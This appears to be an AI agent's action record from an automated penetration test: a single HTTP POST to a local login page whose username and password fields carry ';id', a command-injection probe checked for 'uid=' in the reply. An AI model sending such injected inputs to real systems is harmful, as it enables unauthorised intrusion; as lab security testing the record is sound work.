# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if response contains uid= indicating command injection","directly_call_identifier":"login_cmd_injection_semicolon_id","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin;id\u0026password=test;id","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32780/login.php"}}
```

